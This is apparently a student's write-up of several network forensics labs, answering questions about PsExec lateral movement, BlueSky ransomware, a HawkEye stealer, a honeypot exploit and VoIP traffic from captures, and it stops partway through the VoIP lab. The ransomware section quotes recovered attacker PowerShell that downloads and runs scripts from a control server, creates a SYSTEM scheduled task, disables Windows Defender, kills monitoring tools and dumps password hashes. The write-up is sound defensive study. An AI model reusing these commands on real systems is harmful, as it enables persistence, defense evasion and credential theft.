# Lets do network forensicsssssssssssss
I am tasked with doing all these challenges in ~~1~~ 2 week**s** <img src="pepeluv.png" width="20" height="16" />.

**Lab Cyberdefender**

    PsExec Hunt
    BlueSky Ransomware
    HawkEye
    PacketMaze
    HoneyBot
    Acoustic
    WireDive
**Viblo Asia CTF**

    Netlab 1,2,6,7,8

Lets do it bb.
## PsExec Hunt
I am given a pcap file and I need to asnwer 7 questions.

**Question 1: To effectively trace the attacker's activities within our network, can you identify the IP address of the machine from which the attacker initially gained access?**

I quickly checked the conversations between the known IP address, and found that the IP `10.0.0.130` is yapping a lot with other IPs - that is malicious.

![conversations](/Ps_Exec_img/converssation.png)

"If this IPs is not the first address to be exploited, then why it sends so many packets?" I thought about that when solving this question. So I submited the IP `10.0.0.130`, and that was correct.

![Ques_1](/Ps_Exec_img/Q1.png)

**Question 2: To fully understand the extent of the breach, can you determine the machine's hostname to which the attacker first pivoted?**

**Question 3: Knowing the username of the account the attacker used for authentication will give us insights into the extent of the breach. What is the username utilized by the attacker for authentication?**

I applied the filter to check only the IP `10.0.0.130`, and it did not take so long time for me to find the victim's hostname and the attacker username. Just right after connecting successfully to the target, the attacker logged into the server using the alias `ssales`. I then checked the packet details, and found the name of the machine that the attacker used to connect - `SALES-PC`.

![Q23_inf](/Ps_Exec_img/Q2_3.png)

![Q23_cor](/Ps_Exec_img/Q2_Q3_ans.png)

**Question 4: After figuring out how the attacker moved within our network, we need to know what they did on the target machine. What's the name of the service executable the attacker set up on the target?**

**Question 5: We need to know how the attacker installed the service on the compromised machine to understand the attacker's lateral movement tactics. This can help identify other affected systems. Which network share was used by PsExec to install the service on the target machine?**

Just a few packets after successfully negotiated with the `ADMIN$` machine, the attacker created a file named `PSEXESVC.exe` on the server, and that is our answer.

![Q4_data](/Ps_Exec_img/Q4_data.png)

![Q4_true](/Ps_Exec_img/Q4_5_cor.png)

**Question 6: We must identify the network share used to communicate between the two machines. Which network share did PsExec use for communication?**

Not so far from the packet where we know the name of the target machine, we can see that the client connects to the Inter-Process Communication share `Tree Connect` or `IPC$`.

![Q6_pto](/Ps_Exec_img/Q6_Data.png)

![Q6_f](/Ps_Exec_img/Q6.png)

**Question 7: Now that we have a clearer picture of the attacker's activities on the compromised machine, it's important to identify any further lateral movement. What is the hostname of the second machine the attacker targeted to pivot within our network?**

Carefully investigating the conversation between known IP, I noticed that the attacker IP `10.0.0.130` besides talking to the `ADMIN$: 10.0.0.133`, it also tried to communicate with the IP `10.0.0.131` - that seems suspicious.

![Q7_con](/Ps_Exec_img/conver_Q7.png)

I narrowed down to just the IP `10.0.0.131`, annd I found something that looks like what I found with the `ADMIN$` PC.

![Q7_done](/Ps_Exec_img/Q7.png)

We got our answer.

![Q7](/Ps_Exec_img/done_Q7.png)

## BlueSky Ransomware
### Description
A high-profile corporation that manages critical data and services across diverse industries has reported a significant security incident. Recently, their network has been impacted by a suspected ransomware attack. Key files have been encrypted, causing disruptions and raising concerns about potential data compromise. Early signs point to the involvement of a sophisticated threat actor. Your task is to analyze the evidence provided to uncover the attacker’s methods, assess the extent of the breach, and aid in containing the threat to restore the network’s integrity.
### Solve
We are given a `.pcap` file and a `.evtx` file. I have to answer questions.
```bash
$ ls
BlueSkyRansomware.evtx  BlueSkyRansomware.pcap
```
I looked at the `.pcap` file for a while and I see there are numerous `SYN TCP` packets which indicate a TCP handshake. But the packets are being sent kinda much without the efforts tho complete the handshake. That is a sign of a `SYN` scan.

![SYN](/BlueSky%20Reansomware/First.png)

**Question 1: Knowing the source IP of the attack allows security teams to respond to potential threats quickly. Can you identify the source IP responsible for potential port scanning activity?**

I quickly checked the Endpoints to know what IP addresses involved in the traffic.

![Endpoints](/BlueSky%20Reansomware/Endpoints.png)

There are 2 IP addresses that have the number of packets received and transmitted suspiciously high. One of which should be the answer.

![Q1](/BlueSky%20Reansomware/Q1.png)

**Question 2: During the investigation, it's essential to determine the account targeted by the attacker. Can you identify the targeted account username?**

**Question 3: We need to determine if the attacker succeeded in gaining access. Can you provide the correct password discovered by the attacker?**

I checked the protocol utilized within the suspicous IP answered in Question 1.

![protocol](/BlueSky%20Reansomware/protocol.png)

Looking at the `TCP`, we can ignored the data in `TLS` (as this is encrypted), we can focus in the `TDS` protocol to capture database information.

![data](/BlueSky%20Reansomware/tds_data.png)

Looking at the `Login` packet, we can see the username and the password.

![Q2_Q3](/BlueSky%20Reansomware/Q2_Q3.png)

**Question 4: Attackers often change some settings to facilitate lateral movement within a network. What setting did the attacker enable to control the target host further and execute further commands?**

Just right after the `Login` packet, the attacker send a `SQL` batch that contain multiple commands, including executing the `xp_cmdshell`.

![SQL_batch](/BlueSky%20Reansomware/SQL_batch.png)

This also match with the `.evtx` file.

![exec](/BlueSky%20Reansomware/first_exec.png)

And `xp_cmdshell` should be the answer.

![Q4](/BlueSky%20Reansomware/Q4.png)

**Question 5: Process injection is often used by attackers to escalate privileges within a system. What process did the attacker inject the C2 into to gain administrative privileges?**

Further checking the log file, filtering the Event ID 400.

![winlog](/BlueSky%20Reansomware/winlogon.png)

I noticed that PowerShell has been turned on and was running `winlogon.exe`. This process gain really high privileges in a system, so that should be our answer.

![Q5](/BlueSky%20Reansomware/Q5.png)

**Question 6: Following privilege escalation, the attacker attempted to download a file. Can you identify the URL of this file downloaded?**

Checking the `pcap` file and filtered for `http` protocol, I found that the attacked systems is sending a `GET` method to the C2 server, following the TCP Stream, I found the suspicious URL.

![SUS_URL](/BlueSky%20Reansomware/SUS_URL.png)

The host is the C2, and the file is `checking.ps1`, so we got our answer.

![Q6](/BlueSky%20Reansomware/Q6.png)

**Question 7: Understanding which group Security Identifier (SID) the malicious script checks to verify the current user's privileges can provide insights into the attacker's intentions. Can you provide the specific Group SID that is being checked?**

I extracted the `checking.ps1` file for further investigations.

```bash
$ ls
checking.ps1
$ cat *
$priv = [bool](([System.Security.Principal.WindowsIdentity]::GetCurrent()).groups -match "S-1-5-32-544")
$osver = ([environment]::OSVersion.Version).Major

$WarningPreference = "SilentlyContinue"
[...]
```

I checked the content of the file, and right at the top of the file, I found a bool fuction to check whether the attackers is in the right privilege they wanted.

![Q7](/BlueSky%20Reansomware/Q7.png)

**Question 8: Windows Defender plays a critical role in defending against cyber threats. If an attacker disables it, the system becomes more vulnerable to further attacks. What are the registry keys used by the attacker to disable Windows Defender functionalities? Provide them in the same order found.**

Continue checking the `checking.ps1` file, we can see that the attacker trying to turn off many features of Windows Defender.

```bash
$ ls
checking.ps1
$ cat *
[...]
Function Disable-WindowsDefender {
[...]
 $defenderRegistryPath = "HKLM:\SOFTWARE\Microsoft\Windows Defender"
            $defenderRegistryKeys = @(
                "DisableAntiSpyware",
                "DisableRoutinelyTakingAction",
                "DisableRealtimeMonitoring",
                "SubmitSamplesConsent",
                "SpynetReporting"
            )
[...]
```

We got our answer.

![Q8](/BlueSky%20Reansomware/Q8.png)

**Question 9: Can you determine the URL of the second file downloaded by the attacker?**

Still in the `checking.ps1`, we can see that the first attampt to download a file is shown in the following command.

```bash
$ cat checking.ps1
[...]
Function CleanerEtc {
    $WebClient = New-Object System.Net.WebClient
    $WebClient.DownloadFile("http://87.96.21.84/del.ps1", "C:\ProgramData\del.ps1") | Out-Null
    C:\Windows\System32\schtasks.exe /f /tn "\Microsoft\Windows\MUI\LPupdate" /tr "C:\Windows\System32\cmd.exe /c powershell -ExecutionPolicy Bypass -File C:\ProgramData\del.ps1" /ru SYSTEM /sc HOURLY /mo 4 /create | Out-Null
    Invoke-Expression ((New-Object System.Net.WebClient).DownloadString('http://87.96.21.84/ichigo-lite.ps1'))
}
[...]
```
We got our answer.

![Q9](/BlueSky%20Reansomware/Q9.png)

**Question 10: Identifying malicious tasks and understanding how they were used for persistence helps in fortifying defenses against future attacks. What's the full name of the task created by the attacker to maintain persistence?**

The `checking.ps1` script shows that the attacker was creating a scheduled task using these commands.

```bash
$ cat checking.ps1
[...]
Function CleanerEtc {
    $WebClient = New-Object System.Net.WebClient
    $WebClient.DownloadFile("http://87.96.21.84/del.ps1", "C:\ProgramData\del.ps1") | Out-Null
    C:\Windows\System32\schtasks.exe /f /tn "\Microsoft\Windows\MUI\LPupdate" /tr "C:\Windows\System32\cmd.exe /c powershell -ExecutionPolicy Bypass -File C:\ProgramData\del.ps1" /ru SYSTEM /sc HOURLY /mo 4 /create | Out-Null
    Invoke-Expression ((New-Object System.Net.WebClient).DownloadString('http://87.96.21.84/ichigo-lite.ps1'))
}
[...]
```
This command schedules the task under the name: `\Microsoft\Windows\MUI\LPUpdate`.

We got the answer.

![Q10](/BlueSky%20Reansomware/Q10.png)

**Question 11: Based on your analysis of the second malicious file, What is the MITRE ID of the main tactic the second file tries to accomplish?**

The second file is `del.ps1` which primarily designed to stop process that detects the attacker.

```bash
$ cat del.ps1
Get-WmiObject _FilterToConsumerBinding -Namespace root\subscription | Remove-WmiObject

$list = "taskmgr", "perfmon", "SystemExplorer", "taskman", "ProcessHacker", "procexp64", "procexp", "Procmon", "Daphne"
foreach($task in $list)
{
    try {
        stop-process -name $task -Force
    }
    catch {}
}

stop-process $pid -Force
```
This fits the description of **MITRE ATT&CK Tactics**: `TA0005`

![Q11](/BlueSky%20Reansomware/Q11.png)

**Question 12: What's the invoked PowerShell script used by the attacker for dumping credentials?**

Checking the same function that is used to remain persistance of the attacker, we can see that after successfully sheduled it self, the script then download a file called `ichigo-lite.ps1`.
```bash
```bash
$ cat checking.ps1
[...]
Function CleanerEtc {
    $WebClient = New-Object System.Net.WebClient
    $WebClient.DownloadFile("http://87.96.21.84/del.ps1", "C:\ProgramData\del.ps1") | Out-Null
    C:\Windows\System32\schtasks.exe /f /tn "\Microsoft\Windows\MUI\LPupdate" /tr "C:\Windows\System32\cmd.exe /c powershell -ExecutionPolicy Bypass -File C:\ProgramData\del.ps1" /ru SYSTEM /sc HOURLY /mo 4 /create | Out-Null
    Invoke-Expression ((New-Object System.Net.WebClient).DownloadString('http://87.96.21.84/ichigo-lite.ps1'))
}
[...]
```
Checking the content of the `ichigo-lite.ps1`, we can at the very first command of the script, the attacker is trying to download some other `.ps1` files.

```bash
$ cat ichigo-lite.ps1

Invoke-Expression (New-Object System.Net.WebClient).DownloadString('http://87.96.21.84/Invoke-PowerDump.ps1')
Invoke-Expression (New-Object System.Net.WebClient).DownloadString('http://87.96.21.84/Invoke-SMBExec.ps1')
[...]
```
Extracting the two files from the `.pcap` file, we can read the content of the script (actually, just by looking at the name of the files, we can guess that the `Invoke-SMBExec.ps1` should be the script used to execute command remotely, so the one that is used for dumping credentials should be the remaining one).

```bash
$ cat Invoke-PowerDump.ps1
# Pulled from darkoperator's Posh-SecMod:
#   https://github.com/darkoperator/Posh-SecMod/blob/master/PostExploitation/PostExploitation.psm1
function Invoke-PowerDump
{
  <#
  .SYNOPSIS
     Dumps hashes from the local system. Note: administrative privileges required.
  .DESCRIPTION
    Generate a command for dumping hashes from a Windows System PowerShell.exe -command
    Command must be executed as SYSTEM if ran as administrator it will privilage escalate to SYSTEM
    and execute a hashdump by reading the hashes from the registry.
  .EXAMPLE
    $enc = Get-PostHashdumpScript
    C:\PS>powershell.exe -command $enc
      Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d4afe1d16ae931b74c59d7e1c089c0:::
      Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
      Carlos:1001:aad3b435b51404eeaad3b435b51404ee:62096e5ed83a10cf61cf79cc36738519:::
      HomeGroupUser$:1003:aad3b435b51404eeaad3b435b51404ee:951b271a4b7d1dd7a25e3d9c9f87341e:::
    Executes the compressed command generated by the function and dumps the windows hashes from the registry.
[...]
```
By interpretating the description, we can acknowledge that this script is designed to dump password hashes from the local system's registry, which can be understand using the definition from MITRE ATT&CK as **Credential Dumping**.

![Q12](/BlueSky%20Reansomware/Q12.png)

**Question 13: Understanding which credentials have been compromised is essential for assessing the extent of the data breach. What's the name of the saved text file containing the dumped credentials?**

```bash
 cat ichigo-lite.ps1

Invoke-Expression (New-Object System.Net.WebClient).DownloadString('http://87.96.21.84/Invoke-PowerDump.ps1')
Invoke-Expression (New-Object System.Net.WebClient).DownloadString('http://87.96.21.84/Invoke-SMBExec.ps1')

$hostsContent = Invoke-WebRequest -Uri "http://87.96.21.84/extracted_hosts.txt" | Select-Object -ExpandProperty Content -ErrorAction Stop

$EncodedCommand = "KE5ldy1PYmplY3QgU3lzdGVtLk5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vODcuOTYuMjEuODQvSW52b2tlLVBvd2VyRHVtcC5wczEnKSB8IEludm9rZS1FeHByZXNzaW9uDQoNCg=="
Invoke-Expression -Command ([System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($EncodedCommand)))


$EncodedExec = "SW52b2tlLVBvd2VyRHVtcCB8IE91dC1GaWxlIC1GaWxlUGF0aCAiQzpcUHJvZ3JhbURhdGFcaGFzaGVzLnR4dCI="
Invoke-Expression -Command ([System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($EncodedExec)))


$usernames = @()
$passwordHashes = @()
$hashesContent = Get-Content -Path "C:\ProgramData\hashes.txt" -ErrorAction SilentlyContinue
[...]
```
By checking the `ichigo-lite.ps1`, we can see that the executed command is encoded using base64.
```bash
$ echo "SW52b2tlLVBvd2VyRHVtcCB8IE91dC1GaWxlIC1GaWxlUGF0aCAiQzpcUHJvZ3JhbURhdGFcaGFzaGVzLnR4dCI" | base64 -d
Invoke-PowerDump | Out-File -FilePath "C:\ProgramData\hashes.txt"base64: invalid input
```
We got our answer.

![Q13](/BlueSky%20Reansomware/Q13.png)

**Question 14: Knowing the hosts targeted during the attacker's reconnaissance phase, the security team can prioritize their remediation efforts on these specific hosts. What's the name of the text file containing the discovered hosts?**

Actually, this question has an unintended solution. Just by using the feature "Extract Objects" in Wireshark, and we can know the answer immediately. The intended solution should be checking the content of `ichigo-lite.ps1`

```bash
$ cat ichigo-lite.ps1

Invoke-Expression (New-Object System.Net.WebClient).DownloadString('http://87.96.21.84/Invoke-PowerDump.ps1')
Invoke-Expression (New-Object System.Net.WebClient).DownloadString('http://87.96.21.84/Invoke-SMBExec.ps1')

$hostsContent = Invoke-WebRequest -Uri "http://87.96.21.84/extracted_hosts.txt" | Select-Object -ExpandProperty Content -ErrorAction Stop
[...]
```
We got the answer.

![Q14](/BlueSky%20Reansomware/Q14.png)

**Question 15: After hash dumping, the attacker attempted to deploy ransomware on the compromised host, spreading it to the rest of the network through previous lateral movement activities using SMB. You’re provided with the ransomware sample for further analysis. By performing behavioral analysis, what’s the name of the ransom note file?***

By exporting the malicious file (a virus omg) `javaw.exe` and throw it to VirusTotal, we can not be hacked haahah.

![Virus](/BlueSky%20Reansomware/Virustotal.png)

We got the answer.

![Q15](/BlueSky%20Reansomware/Q15.png)

**Question 16: In some cases, decryption tools are available for specific ransomware families. Identifying the family name can lead to a potential decryption solution. What's the name of this ransomware family?**

This question is actually an OSINT question, after some googling efforts, I got the answer.

![Q16](/BlueSky%20Reansomware/Q16.png)

## HawkEye
### Scenario
An accountant at your organization received an email regarding an invoice with a download link. Suspicious network traffic was observed shortly after opening the email. As a SOC analyst, investigate the network trace and analyze exfiltration attempts.
### Solve
We are given one `.pcap` file.
```bash
$ ls
stealer.pcap
```
![Q123](/HawkEye/pcap.png)

Just by looking at the interface and the **Capture File Properties**, we can easily answer the first three question.
**Question 1: How many packets does the capture have?**

![Q1](/HawkEye/Q1.png)

**Question 2: At what time was the first packet captured?**

![Q2](/HawkEye/Q2.png)

**Question 3: What is the duration of the capture?**

![Q3](/HawkEye/Q3.png)

**Question 4: What is the most active computer at the link level?**

By checking the Conversations, we can now what computer yap the most.

![Q4](/HawkEye/Q4_yap.png)

We got the answer.

![Q4](/HawkEye/Q4.png)

**Question 5: Manufacturer of the NIC of the most active system at the link level?**

By searching the MAC Address found in the question 4, I know that the manufacturer of the device is HP.

![Q5](/HawkEye/Q5.png)

**Question 6: Where is the headquarter of the company that manufactured the NIC of the most active computer at the link level?**

The headquarter of HP Inc.'s located in Palo ALto, California, USA.

![Q6](/HawkEye/Q6.png)

**Question 7: The organization works with private addressing and netmask /24. How many computers in the organization are involved in the capture?**

Checking the Endpoints, there are some IP Addresses involved in the file.

![Endpoints](/HawkEye/Endpoints.png)

`10.4.10.255` is a broadcast subnet. `224.0.0.252` aka IGMP, used by routers and switches. `224.0.0.252` or LLMNR (Link-Local Multicase Name Resolution) used by Windows computers to find each other. `239.255.255.250` aka SSDP, used for UPnP to discover devices like printers, etc. `255.255.255.255` is the global broadcast address. `23.229.162.69` owned by GoDaddy.com, LLC. `216.58.193.131` owned by Google. `217.182.138.150` belongs to OVH SAS (a hosting provider).

The remaining 3 IPs are: `10.4.10.2`, `10.4.10.4`, `10.4.10.132`. These are the three computers of the organizations.

![Q7](/HawkEye/Q7.png)

**Question 8: What is the name of the most active computer at the network level?**

By looking at the `DHCP` protocol packet (The "Im new baby"), we can grasp the hostname of `10.4.10.132`.

![DHCP](/HawkEye/DHCP.png)

We got the answer.

![Q8](/HawkEye/Q8.png)

**Question 9: What is the IP of the organization's DNS server?**

Checking the packet using the DNS protocol, we can see two devices are communicating with each other. One is `10.4.10.132` - the device yap the most, so the other must be the DNS server.

![Q9](/HawkEye/Q9.png)

**Question 10: What domain is the victim asking about in packet 204?**

Go to the packet 204.

![204](/HawkEye/204.png)

We got the answer.

![Q10](/HawkEye/Q10.png)

**Question 11: What is the IP of the domain in the previous question?**

Checking the packet where the DNS server response to the device after asking the broadcast IP.

![sus_IP](/HawkEye/206_IP.png)

We got our answer.

![Q11](/HawkEye/Q11.png)

**Question 12: Indicate the country to which the IP in the previous section belongs.**

By searching the Internet, we gained this result.

![IP_location](/HawkEye/IP_lo.png)

We got the answer.

![Q12](/HawkEye/Q12.png)

**Question 13: What operating system does the victim's computer run?**

I checked for the User-Agent of the IP `10.4.10.132` in any `HTTP` packet that this computer involved in.

![OS](/HawkEye/OS.png)

We got the answer.

![Q13](/HawkEye/Q13.png)

**Question 14: What is the name of the malicious file downloaded by the accountant?**

Using the same image I attached in the question 13, we know the file is `tkraw_Protected99.exe`.

![Q14](/HawkEye/Q14.png)

**Question 15: What is the md5 hash of the downloaded file?**

I extracted the file and upload it to VirusTotal.

![md5](/HawkEye/VirusTotal.png)

We got the answer.

![Q15](/HawkEye/Q15.png)

**Question 16: What software runs the webserver that hosts the malware?**

I check the TCP flow that related to the download of the suspicious file.

![Server](/HawkEye/Server.png)

We got the answer.

![Q16](/HawkEye/Q16.png)

**Question 17: What is the public IP of the victim's computer?**

The IP `10.4.10.132` visited the website `whatismyipaddress`, and luckily, they talk to each other using `HTTP`.

![IP_Public](/HawkEye/IP_leak.png)

We got the answer.

![Q17](/HawkEye/Q17.png)

**Question 18: In which country is the email server to which the stolen information is sent?**

Checking the `SMTP` protocol, I found that there were only two IPs talking to each other. One is the organzation's computer, the other is the IP of the server we need to OSINT:D.

![SMTP](/HawkEye/SMTP.png)

Continue OSINTing.

![SMTP_location](/HawkEye/SMTP_loca.png)

We got the answer.

![Q18](/HawkEye/Q18.png)

**Question 19: Analyzing the first extraction of information. What software runs the email server to which the stolen data is sent?**

Following the SMTP (TCP) stream, I checked the header.

![Header](/HawkEye/SMTP_Server.png)

We got the answer.

![Q19](/HawkEye/Q19.png)

**Question 20: To which email account is the stolen information sent?**

Sent it to itself? Thats weird.

![self](/HawkEye/self_sent.png)

We got the answer.

![Q20](/HawkEye/Q20.png)

**Question 21: What is the password used by the malware to send the email?**

Decode Base64.

![b64](/HawkEye/b64_encoded_data.png)

UGFzc3dvcmQ6 => Password:

U2FsZXNAMjM= => Sales@23

![Q21](/HawkEye/Q21.png)

**Question 22: Which malware variant exfiltrated the data?**

Decode base64 of the data in the SMTP (TCP) stream.

![mal_var](/HawkEye/mal_var.png)

We got the answer.

![Q22](/HawkEye/Q22.png)

**Question 23: What are the bankofamerica access credentials? (username:password)**

Further investigate the base64 decoded data.

![b64_cre](/HawkEye/b64_cre.png)

We got the answer.

![Q23](/HawkEye/Q23.png)

**Question 24: Every how many minutes does the collected data get exfiltrated?**

It can be seen in the `.pcap` file that the data resend (:DD) every 10 minutes.

![10](/HawkEye/10min.png)

We got the answer.

![Q24](/HawkEye/Q224.png)

## PacketMaze
### Scenario
A company's internal server has been flagged for unusual network activity, with multiple outbound connections to an unknown external IP. Initial analysis suggests possible data exfiltration. Investigate the provided network logs to determine the source and method of compromise.

### Solve
I am given a `.pcapng` file. I have to answer 11 questions.
```bash
$ ls
UNODC-GPC-001-003-JohnDoe-NetworkCapture-2021-04-29.pcapng
```
**Question 1: What is the FTP password?**

Checking the packets that were transferred using the `FTP` protocol.

![ftp](/PacketMaze/ftp_Q1.png)

We got the answer.

![Q1](/PacketMaze/Q1.png)

**Question 2: What is the IPv6 address of the DNS server used by 192.168.1.26?**

Cheking the packets used `DNS` protocol.

![DNS_Server](/PacketMaze/dns_ser.png)

We can see that the IPv6 `fe80::c80b:adff:feaa:1db7` is answering (response) to the query sent by the other IPv6 Address (in the image). So that should be the answer.

![Q2](/PacketMaze/Q2.png)

**Question 3: What domain is the user looking up in packet 15174?**

Go to packet 15174.

![15174](/PacketMaze/15174.png)

We got the answer.

![Q3](/PacketMaze/Q3.png)

**Question 4: How many UDP packets were sent from 192.168.1.26 to 24.39.217.246?**

Filtering all the required packets can give us the answer.

![cond](/PacketMaze/condi.png)

There are 10 packets.

![Q4](/PacketMaze/Q4.png)

**What is the MAC address of the system under investigation in the PCAP file?**

Focus on the IP `191.168.1.26`.

![foc](/PacketMaze/focus.png)

Checking the header of any packets that comes from that IP. We got the answer.

![Q5](/PacketMaze/Q5.png)

**Question 6: What was the camera model name used to take picture 20210429_152157.jpg?**

Extract the specified image, and check for the metadata.

```bash
$ exiftool 20210429_152157.jpg
ExifTool Version Number         : 12.76
File Name                       : 20210429_152157.jpg
Directory                       : .
File Size                       : 8.0 MB
File Modification Date/Time     : 2025:12:10 09:21:43+00:00
File Access Date/Time           : 2025:12:10 13:39:09+00:00
File Inode Change Date/Time     : 2025:12:10 09:21:48+00:00
File Permissions                : -rwxrwxrwx
File Type                       : JPEG
File Type Extension             : jpg
MIME Type                       : image/jpeg
Exif Byte Order                 : Big-endian (Motorola, MM)
Camera Model Name               : LM-Q725K
Orientation                     : Rotate 90 CW
[...]
```

That is `LM-Q725K`.

![Q6](/PacketMaze/Q6.png)

**Question 7: What is the ephemeral public key provided by the server during the TLS handshake in the session with the session ID: da4a0000342e4b73459d7360b4bea971cc303ac18d29b99067e46d16cc07f4ff?**

Checking the required packet.

![handshake](/PacketMaze/handshake.png)

We got a very longgggggggggggg answer.

![Q7](/PacketMaze/Q7.png)

**Question 8: What is the first TLS 1.3 client random that was used to establish a connection with protonmail.com?**

Filtering the packet.

![tls13](/PacketMaze/tls13.png)

Another longgggggggggggggggg answer.

![Q8](/PacketMaze/Q8.png)

**Question 9: Which country is the manufacturer of the FTP server’s MAC address registered in?**

There are two devices talking to each other using `FTP`, we know one IP is from the device under investigation (Question 5), so the other one must be the one we need to check.

![FT_ServerP](/PacketMaze/ftp_Conver.png)

After some OSINT efforts, we got the answer.

![Q9](/PacketMaze/Q9.png)

**Question 10: What time was a non-standard folder created on the FTP server on the 20th of April?**

Checking the `ftp-data`.

![ftp_data](/PacketMaze/ftp_data.png)

The one we need to focus is `ftp` folder. That is our answer.

![Q10](/PacketMaze/Q10.png)

**Question 11: What URL was visited by the user and connected to the IP address 104.21.89.171?**

Checking the tcp stream related the the process of receving information.

![dfir](/PacketMaze/dfit.png)

That is our answer.

![Q11](/PacketMaze/Q11.png)

## HoneyBOT Lab
### Scenario
A PCAP analysis exercise highlighting attacker's interactions with honeypots and how automatic exploitation works.. (Note that the IP address of the victim has been changed to hide the true location.)

As a SOC analyst, analyze the artifacts and answer the questions.
### Solve
I am given a `.pcap` file, and I have to answer 14 questions.

**Question 1: What is the attacker's IP address?**

**Question 2: What is the target's IP address?**

Checking the conversations in the file.

![con](/HoneyBot/att_ip.png)

There are just two IPs, one starts with `192.`, and the other is `98.114.205.102`. To be honest, although both are not local IP, but the `98.114.205.102` seems more suspicious when it comes to talking about the attacker's IP.

![Q1](/HoneyBot/Q1.png)

![Q2](/HoneyBot/Q2.png)

**Question 3: Provide the country code for the attacker's IP address (a.k.a geo-location).**

This is an OSINT question, visit any website that provide checking IP address services, and we can easily get the answer.

![Q3](/HoneyBot/Q3.png)

**Question 4: How many TCP sessions are present in the captured traffic?**

![TCP](/HoneyBot/TCP.png)

There are 5 sessions.

![Q4](/HoneyBot/Q4.png)

**Question 5: How long did it take to perform the attack (in seconds)?**

Checking the `Capture File Properties`.

![properties](/HoneyBot/propo.png)

16 seconds.

![Q5](/HoneyBot/Q5.png)

**Question 6: Provide the CVE number of the exploited vulnerability.**

In packet 38, we can see that it contains the DCERPC command, which is a function within Windows RPC that allows an attacker to alter domain controller settings.

![DCERPC](/HoneyBot/DCERPC.png)

It appears the attacker exploited this function to achieve remote privilege escalation or to alter domain configurations. This specific attack signature identifies the vulnerability as `CVE-2003-0533`, a critical remote code execution flaw found in the Microsoft Local Security Authority Subsystem Service (LSASS.exe).

![Q6](/HoneyBot/Q6.png)

**Question 7: Which protocol was used to carry over the exploit?**

Filtering the packet relating to the attack process, we can see that it used `SMB`.

![SMB](/HoneyBot/SMB.png)

Actually, we can bruteforce all the possible options instead:D.

![Q7](/HoneyBot/Q7.png)

**Question 8: Which protocol did the attacker use to download additional malicious files to the target system?**

We can observe the pattern of the `FTP` command in the `TCP` stream.

![FTP](/HoneyBot/ftp.png)

I was trying `TCP` until I realised I was stupid:D.

![Q8](/HoneyBot/Q8.png)

**Question 9: What is the name of the downloaded malware?**

Clearly in the image attached in the previous question, that is `ssms.exe`.

![ssms](/HoneyBot/ssms.png)

**Question 10: The attacker's server was listening on a specific port. Provide the port number.**

Checking the conversations, we can see that the durations used for port `8884` was the largest number in the chart.

![duration](/HoneyBot/dura.png)

Or maybe I can just bruteforce all the possible answer:DDD.

![Q10](/HoneyBot/Q10.png)

**Question 11: When was the involved malware first submitted to VirusTotal for analysis? Format: YYYY-MM-DD**

Extract the data in the TCP stream.

![maldat](/HoneyBot/maldat.png)

Check the sha256sum of the received file.

```bash
$ sha256sum mal.dat
b14ccb3786af7553f7c251623499a7fe67974dde69d3dffd65733871cddf6b6d  mal.dat
```

OSINTing.

![osint](/HoneyBot/virus.png)

Man, that is so long ago.

![Q11](/HoneyBot/Q11.png)

**Question 12: What is the key used to encode the shellcode?**

After some OSINT efforts, I can explain the solution of this question like this (sorry if there are anything that is not correct):

Checking the raw data from packet 38 - part of the SMB/DCERPC structure. Now we need to look at the hex data. We are looking for the "decoder stub" at the beginning of the exploit shellcode.  We need to find a sequence of 90 bytes (NOPs - No Operation), which attackers use as a "landing pad" for their code. Immediately after the 90s, there will be the Decoder Stub. The critical instruction we want to find is the XOR instruction. In x86 assembly, `XOR [register], key` usually shows up as bytes `80 34 0A 99`.

    80 34 0A: This is the opcode for XOR BYTE PTR [EDX+ECX], ...

    99: This is the key.

![key](/HoneyBot/38.png)

So `0x99` is our answer. 

![Q12](/HoneyBot/Q12.png)

**Question 13: What is the port number the shellcode binds to?**

After successful exploit in packet 38, the following packet shows that shellcode binds to the port `1957`.

![1957](/HoneyBot/port.png)

Another question can be bruteforced:D.

![Q13](/HoneyBot/Q13.png)

**Question 14: The shellcode used a specific technique to determine its location in memory. What is the OS file being queried during this process?**

I think my solution is kinda unintended:D.

![kernel](/HoneyBot/kernel.png)

So the answer should be `kernel32.dll`.

![Q14](/HoneyBot/Q14.png)

## Acoustic Lab
### Scenario
This lab takes you into the world of voice communications on the internet. VoIP is becoming the de-facto standard for voice communication. As this technology becomes more common, malicious parties have more opportunities and stronger motives to control these systems to conduct nefarious activities. This challenge was designed to examine and explore some of the attributes of the SIP and RTP protocols. 

 

Lab Files:

    "log.txt" was generated from an unadvertised, passive honeypot located on the internet such that any traffic destined to it must be nefarious. Unknown parties scanned the honeypot with a range of tools, and this activity is represented in the log file.

    The IP address of the honeypot has been changed to "honey.pot.IP.removed". In terms of geolocation, pick your favorite city.

    The MD5 hash in the authorization digest is replaced with "MD5_hash_removedXXXXXXXXXXXXXXXX"

    Some octets of external IP addresses have been replaced with an "X"

    Several trailing digits of phone numbers have been replaced with an "X"

    Assume the timestamps in the log files are UTC.

    "Voip-trace.pcap" was created by honeynet members for this forensic challenge to allow participants to employ network analysis skills in the VOIP context.
As a SOC analyst, analyze the artifacts and answer the questions.
### Solve
#### Note: I need to understand this page: https://en.wikipedia.org/wiki/Real-time_Transport_Protocol before proceeding with this challenge.
Ooh, sounds fun just read the scenario. We are given 2 files. I have to answer 14 questions.

```bash
$ ls
Voip-trace.pcap  log.txt
```

**Question 1: What is the transport protocol being used?**

At first, I was thinking it is either `SIP` or `RTP`.

![UDP](/Acoustic/protocol.png)

But after checking the `Protocol Hierachy`, I realised that it is both and the main protocol is `UDP`.

![Q1](/Acoustic/Q1.png)

**Question 2: The attacker used a bunch of scanning tools that belong to the same suite. Provide the name of the suite.**

Checking the `log.txt` file, I see that there are multiple attempts in sending initial "hello" from the `User-Agent: friendly-scanner`.
```bash
Message:

OPTIONS sip:100@honey.pot.IP.removed SIP/2.0
Via: SIP/2.0/UDP 127.0.0.1:5061;branch=z9hG4bK-2159139916;rport
Content-Length: 0
From: "sipvicious"<sip:100@1.1.1.1>; tag=X_removed
Accept: application/sdp
User-Agent: friendly-scanner
To: "sipvicious"<sip:100@1.1.1.1>
Contact: sip:100@127.0.0.1:5061
CSeq: 1 OPTIONS
Call-ID: 845752980453913316694142
Max-Forwards: 70
```
